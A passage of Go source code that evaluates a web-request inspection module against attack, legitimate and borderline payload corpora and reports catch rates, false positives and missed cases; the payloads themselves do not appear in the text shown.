		}
	}
	return out
}

// FalsePositiveCases returns the legitimate cases the module
// stopped. Borderline cases are never included.
func (r Report) FalsePositiveCases() []CaseResult {
	var out []CaseResult
	for _, c := range r.Cases {
		if !c.Attack && !c.Borderline && c.Caught {
			out = append(out, c)
		}
	}
	return out
}

// BorderlineStoppedCases returns the borderline-legitimate cases
// the module stopped, for inspecting over-blocking by name. These
// are measured outcomes, not false positives.
func (r Report) BorderlineStoppedCases() []CaseResult {
	var out []CaseResult
	for _, c := range r.BorderlineCases {
		if c.Caught {
			out = append(out, c)
		}
	}
	return out
}

// String renders the report as the category table plus headline
// rates and the missed/false-positive name lists, ready for
// t.Log("\n" + rep.String()).
func (r Report) String() string {
	var b strings.Builder
	fmt.Fprintf(&b, "module %s\n", r.Module)
	for _, st := range r.Categories {
		fmt.Fprintf(&b, "category %-10s caught %d/%d (%.0f%%), scored-only %d\n",
			st.Category, st.Caught, st.Total, 100*st.CatchRate(), st.ScoredOnly)
	}
	fmt.Fprintf(&b, "attack corpus: %d payloads, caught %d (%.1f%%), scored-only %d, missed %d\n",
		r.AttackTotal, r.AttackCaught, 100*r.CatchRate(),
		r.AttackScoredOnly, r.AttackTotal-r.AttackCaught-r.AttackScoredOnly)
	fmt.Fprintf(&b, "legit corpus: %d payloads, false positives %d (%.1f%%)\n",
		r.LegitTotal, r.FalsePositives, 100*r.FalsePositiveRate())
	fmt.Fprintf(&b, "borderline legit corpus (measured only, not false positives): %d payloads, stopped %d (%.1f%%), scored-only %d\n",
		r.BorderlineTotal, r.BorderlineStopped, 100*r.BorderlineStopRate(), r.BorderlineScoredOnly)
	if r.InvalidDecisions > 0 {
		fmt.Fprintf(&b, "invalid decisions: %d\n", r.InvalidDecisions)
	}
	missed := r.Missed()
	names := make([]string, 0, len(missed))
	for _, c := range missed {
		if c.ScoredOnly() {
			names = append(names, fmt.Sprintf("%s (scored %d via %s)",
				c.Payload.Name, c.Decision.Score, c.Decision.RuleID))
		} else {
			names = append(names, c.Payload.Name)
		}
	}
	sort.Strings(names)
	fmt.Fprintf(&b, "missed/scored-only attacks (%d): %s", len(names), strings.Join(names, "; "))
	if fps := r.FalsePositiveCases(); len(fps) > 0 {
		fpNames := make([]string, 0, len(fps))
		for _, c := range fps {
			fpNames = append(fpNames, fmt.Sprintf("%s (-> %s via %s)",
				c.Payload.Name, c.Decision.Action, c.Decision.RuleID))
		}
		sort.Strings(fpNames)
		fmt.Fprintf(&b, "\nfalse positives (%d): %s", len(fpNames), strings.Join(fpNames, "; "))
	}
	if stopped := r.BorderlineStoppedCases(); len(stopped) > 0 {
		stoppedNames := make([]string, 0, len(stopped))
		for _, c := range stopped {
			stoppedNames = append(stoppedNames, fmt.Sprintf("%s (-> %s via %s)",
				c.Payload.Name, c.Decision.Action, c.Decision.RuleID))
		}
		sort.Strings(stoppedNames)
		fmt.Fprintf(&b, "\nborderline stopped, measured only (%d): %s", len(stoppedNames), strings.Join(stoppedNames, "; "))
	}
	return b.String()
}

// Evaluate feeds every attack, legitimate and borderline payload
// to m, one fresh RequestContext per payload, and summarises the
// outcome. A payload counts as caught only when the decision stops
// the request (block, challenge or rate-limit); log/score-only
// decisions are counted separately as scored-only. Borderline
// outcomes are measured in their own totals and cases and never
// counted as false positives.
//
// Evaluate makes no assertions: thresholds are the caller's to
// set from a measured baseline (see the package comment). It
// panics on a nil module, which is always a caller bug; a nil ctx
// means context.Background().
func Evaluate(ctx context.Context, m core.Module) Report {
	if m == nil {
		panic("crscorpus: Evaluate: nil module")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	rep := Report{Module: m.Name()}

	byCat := map[string]*CategoryStat{}
	for _, p := range attackCorpus {
		d := m.Inspect(ctx, p.RequestContext())
		c := CaseResult{Payload: p, Attack: true, Decision: d, Caught: d.Action.Terminal()}
		rep.Cases = append(rep.Cases, c)
		rep.AttackTotal++
		if !d.Valid() {
			rep.InvalidDecisions++
		}
		st := byCat[p.Category]
		if st == nil {
			st = &CategoryStat{Category: p.Category}
			byCat[p.Category] = st
		}
		st.Total++
		switch {
		case c.Caught:
			rep.AttackCaught++
			st.Caught++
		case c.ScoredOnly():
			rep.AttackScoredOnly++
			st.ScoredOnly++
		}
	}
	for _, st := range byCat {
		rep.Categories = append(rep.Categories, *st)
	}
	sort.Slice(rep.Categories, func(i, j int) bool {
		return rep.Categories[i].Category < rep.Categories[j].Category
	})

	for _, p := range legitCorpus {
		d := m.Inspect(ctx, p.RequestContext())
		c := CaseResult{Payload: p, Attack: false, Decision: d, Caught: d.Action.Terminal()}
		rep.Cases = append(rep.Cases, c)
		rep.LegitTotal++
		if !d.Valid() {
			rep.InvalidDecisions++
		}
		if c.Caught {
			rep.FalsePositives++
		}
	}

	for _, p := range borderlineLegitCorpus {
		d := m.Inspect(ctx, p.RequestContext())
		c := CaseResult{Payload: p, Attack: false, Borderline: true, Decision: d, Caught: d.Action.Terminal()}
		rep.BorderlineCases = append(rep.BorderlineCases, c)
		rep.BorderlineTotal++
		if !d.Valid() {
			rep.InvalidDecisions++
		}
		switch {
		case c.Caught:
			rep.BorderlineStopped++
		case c.ScoredOnly():
			rep.BorderlineScoredOnly++
		}
	}
	return rep
}
